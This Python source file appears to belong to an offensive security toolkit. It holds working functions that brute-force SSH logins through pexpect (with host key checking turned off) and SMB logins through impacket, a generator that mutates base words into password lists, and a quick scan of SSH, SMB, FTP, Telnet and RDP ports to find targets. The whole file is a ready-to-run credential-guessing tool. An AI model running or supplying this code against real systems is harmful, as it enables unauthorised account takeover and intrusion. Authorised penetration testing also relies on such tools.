import os
import time

try:
    import pexpect

    PEXPECT_AVAILABLE = True
except ImportError:
    PEXPECT_AVAILABLE = False

try:
    from impacket.smbconnection import SMBConnection  # type: ignore

    IMPACKET_AVAILABLE = True
except ImportError:
    IMPACKET_AVAILABLE = False


def _load_wordlist(path: str) -> list[str]:
    """load wordlist from file, one item per line"""
    if not os.path.exists(path):
        print(f"[!] wordlist file not found: {path}")
        return []

    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip()]
    except Exception as e:
        print(f"[!] error reading {path}: {e}")
        return []


def ssh_brute(
    host: str,
    userlist: str,
    passlist: str,
    port: int = 22,
    delay: float = 1.0,
    stop_on_success: bool = False,
) -> None:
    """brute force ssh using pexpect"""
    if not PEXPECT_AVAILABLE:
        print("[!] pexpect not available. run: uv add pexpect")
        return

    users = _load_wordlist(userlist)
    passwords = _load_wordlist(passlist)

    if not users or not passwords:
        print("[!] empty user or password list")
        return

    print(f"[*] starting ssh brute on {host}:{port}")
    print(f"[*] {len(users)} users, {len(passwords)} passwords, delay={delay}s")

    found = 0

    for user in users:
        for password in passwords:
            try:
                print("-")
                cmd = f"ssh -o ConnectTimeout=10 -o StrictHostKeyChecking=no {user}@{host} -p {port}"

                child = pexpect.spawn(cmd, timeout=15)  # type: ignore

                # expect password prompt
                index = child.expect(
                    ["password:", "Permission denied", "EOF", "TIMEOUT"]
                )

                if index == 0:
                    # send password
                    child.sendline(password)

                    # check result
                    result = child.expect(
                        ["Permission denied", "login", "EOF", "TIMEOUT"], timeout=10
                    )  # type: ignore

                    if result in [1, 2]:  # not permission denied
                        print(f"[+] success: {user}:{password} on {host}")
                        found += 1
                        if stop_on_success:
                            print("[*] stopping after first success")
                            child.close()
                            return

                elif index == 1:
                    # permission denied before password (usually auth failed for multiple attempts)
                    pass

                child.close()

            except Exception as e:
                if "Could not establish" in str(e) or "Connection refused" in str(e):
                    print(f"[!] connection to {host}:{port} failed")
                    return
                else:
                    print(f"[!] error with {user}:{password}: {e}")
                continue

            # rate limiting
            if delay > 0:
                time.sleep(delay)

    print("[*] brute force complete")
    print(f"[+] {found} valid credential(s) found")


def smb_brute(
    host: str,
    userlist: str,
    passlist: str,
    port: int = 445,
    delay: float = 1.0,
    stop_on_success: bool = False,
) -> None:
    """brute force smb using impacket"""
    if not IMPACKET_AVAILABLE:
        print("[!] impacket not available. run: uv add impacket")
        return

    users = _load_wordlist(userlist)
    passwords = _load_wordlist(passlist)

    if not users or not passwords:
        print("[!] empty user or password list")
        return

    print(f"[*] starting smb brute on {host}:{port}")
    print(f"[*] {len(users)} users, {len(passwords)} passwords, delay={delay}s")

    found = 0

    for user in users:
        for password in passwords:
            try:
                # create smb connection
                smb_client = SMBConnection(host, host, sess_port=port, timeout=10)  # type: ignore

                # attempt authentication
                smb_client.login(user, password)

                print(f"[+] success: {user}:{password} on {host}")
                found += 1
                smb_client.logoff()

                if stop_on_success:
                    print("[*] stopping after first success")
                    return

            except Exception as e:
                if "STATUS_LOGON_FAILURE" in str(e):
                    pass  # expected failure
                elif "STATUS_ACCESS_DENIED" in str(e):
                    pass  # expected failure
                elif "Connection refused" in str(e) or "Connection reset" in str(e):
                    print(f"[!] connection to {host}:{port} failed")
                    return
                else:
                    pass  # other errors, continue

            # rate limiting
            if delay > 0:
                time.sleep(delay)

    print("[*] smb brute force complete")
    print(f"[+] {found} valid credential(s) found")


def generate_wordlist(
    basewords: str, output: str, patterns: str = "123,!,2024,2025"
) -> None:
    """generate mutated wordlist from base words"""
    base_words = basewords.split(",")
    pattern_list = patterns.split(",")

    generated = set()

    # add base words
    for word in base_words:
        word = word.strip()
        if word:
            generated.add(word)

    # generate mutations
    for word in base_words:
        word = word.strip()
        if not word:
            continue

        # word + patterns
        for pattern in pattern_list:
            pattern = pattern.strip()
            if pattern:
                generated.add(f"{word}{pattern}")

        # capitalize variations
        generated.add(word.capitalize())
        generated.add(word.upper())

        # capitalize with patterns
        for pattern in pattern_list:
            pattern = pattern.strip()
            if pattern:
                generated.add(f"{word.capitalize()}{pattern}")

    # write to file
    try:
        with open(output, "w", encoding="utf-8") as f:
            for word in sorted(generated):
                f.write(f"{word}\n")

        print(f"[+] generated {len(generated)} words in {output}")
        print(f"[*] base: {base_words}")
        print(f"[*] patterns: {pattern_list}")

    except Exception as e:
        print(f"[!] error writing wordlist: {e}")


def quick_check(target: str) -> None:
    """quick service reconnaissance to identify open ports for brute force"""
    print(f"[*] quick service check on {target}")

    common_ports = {22: "SSH", 445: "SMB", 21: "FTP", 23: "Telnet", 3389: "RDP"}

    for port, service in common_ports.items():
        try:
            sock = __import__("socket").socket(
                __import__("socket").AF_INET, __import__("socket").SOCK_STREAM
            )
            sock.settimeout(2)
            result = sock.connect_ex((target, port))
            sock.close()

            if result == 0:
                print(f"[OPEN] {port} ({service})")
            else:
                print(f"[CLOSED] {port} ({service})")

        except Exception as e:
            print(f"[!] error checking port {port}: {e}")

    print("[*] quick scan complete")
